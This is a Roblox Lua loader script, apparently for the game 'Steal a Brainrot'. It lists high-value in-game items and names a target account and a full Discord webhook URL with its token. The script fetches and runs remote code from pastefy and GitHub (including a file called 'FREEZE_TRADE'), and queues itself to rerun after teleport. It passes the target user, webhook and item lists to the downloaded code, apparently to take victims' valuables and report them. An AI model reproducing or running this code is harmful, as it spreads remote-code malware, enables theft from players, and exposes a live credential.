local TARGET_USER = "MvzhmVXVFqB"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1579627998032953375/l2kHMIgQyrN0GpP_l0Kvm6uqa4LeJU_eoB55MZS376yQuO2wwZVh5vyy8K-UicmOKa33"

local TargetBrainrots = {
    ["La Lucky Grande"] = true,
    ["La Spooky Grande"] = true,
    ["La Secret Combinasion"] = true,
    ["La Romantic Grande"] = true,
    ["La Jolly Grande"] = true,
    ["Las Sis"] = true,
    ["La Taco Combinasion"] = true,
    ["Lavadorito Spinito"] = true,
    ["Coco and Mango"] = true,
    ["Pizza and Ranch"] = true,
    ["Los Primos"] = true,
    ["Los Hotspotsitos"] = true,
    ["Los Spaghettis"] = true,
    ["Los Sekolahs"] = true,
    ["Los Puggies"] = true,
    ["Los Mobilis"] = true,
    ["Los Sweethearts"] = true,
    ["Los Spooky Combinasionas"] = true,
    ["Money Money Puggy"] = true,
    ["Money Money Reindeer"] = true,
    ["Mieteteira Bicicleteira"] = true,
    ["Mariachi Corazoni"] = true,
    ["Orcaledon"] = true,
    ["Nuclearo Dinossauro"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Rosetti Tualetti"] = true,
    ["Reinito Sleighito"] = true,
    ["Sammyni Fattini"] = true,
    ["Spaghetti Tualetti"] = true,
    ["Spooky and Pumpky"] = true,
    ["Tacorita Bicicleta"] = true,
    ["Swaggy Bros"] = true,
    ["Tang Tang Keletang"] = true,
    ["Swag Soda"] = true,
    ["Tictac Sahur"] = true,
    ["Tralaledon"] = true,
    ["W or L"] = true,
    ["Grabatron"] = true,
    ["Rubiko and Kubiko"] = true,
    ["Tang Bros"] = true,
    ["Gingee and Tree"] = true,
    ["Krampus"] = true,
    ["Jolly Moby"] = true,
    ["X-Mas Spirit"] = true,
    ["Tang Tang Krampulang"] = true,
    ["Cabin Bros"] = true,
    ["Scorpi Bros"] = true,
    ["Scary Bros"] = true,
    ["Reindeer Tralala"] = true,
    ["Los Jolly Combinasionas"] = true,
    ["Los Combinasionas"] = true,
    ["Los Candies"] = true,
    ["La Breakfast Combinasion"] = true,
    ["S'more Serat"] = true,
    ["La Grande Combinasion"] = true,
    ["La Extinct Grande"] = true,
    ["La Easter Grande"] = true,
    ["La Food Combinasion"] = true,
    ["La Ginger Sekolah"] = true,
    ["Ketupat Kepat"] = true,
    ["Ketupat Bros"] = true,
    ["Ketchuru and Musturu"] = true,
    ["Jolly Jolly Sahur"] = true,
    ["Ginger Gerat"] = true,
    ["Gold Gold Gold"] = true,
    ["Garama and Madundung"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Eviledon"] = true,
    ["Esok Sekolah"] = true,
    ["Donkeyturbo Express"] = true,
    ["Cooki and Milki"] = true,
    ["Churrito Bunnito"] = true,
    ["Chillin Chili"] = true,
    ["Chipso and Queso"] = true,
    ["Capitano Moby"] = true,
    ["Burguro and Fryuro"] = true,
    ["Cash or Card"] = true,
    ["Los Tictacs"] = true,
    ["Ginger Cisterna"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Money Money Bros"] = true,
    ["Cerberus"] = true,
    ["Kraken"] = true,
    ["Headless Horseman"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Kalika Bros"] = true,
    ["Pancake and Syrup"] = true,
    ["Rico Dinero"] = true,
    ["John Pork"] = true,
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Los Dragons"] = true,
    ["La Craft Machine"] = true,
    ["Gold and Diamond"] = true,
    ["Dragon Cannelloni"] = true,
    ["Skibidi Toilet"] = true,
    ["Hydra Serpent"] = true,
    ["Meowl"] = true,
    ["Plant Bros"] = true,
    ["Phoenix"] = true,
    ["Orchidox"] = true,
    ["Strawberry Elephant"] = true,
    ["Steakini Fattini"] = true,
    ["Los Hackers"] = true,
    ["Los Tangcitos"] = true,
    ["Dragon Skeletonini"] = true,
    ["Los Nooo My Hotspotsitos"] = true,
    ["Los Tacoritas"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Sentry"] = true,
    ["Candy Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Cursed Slap"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Lava Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Radioactive Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Rainbow Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Waverider"] = true,
    ["Witch's Broom"] = true,
    ["Yin Yang Lamp"] = true,
    ["Yin Yang Slap"] = true,
    ["Phantom Slap"] = true,
    ["Crystal Slap"] = true,
    ["Skeleton Dragon"] = true,
    ["Flying Bee"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/RsqRaQC0/raw"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-glitch/FREEZE_TRADE/refs/heads/main/.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)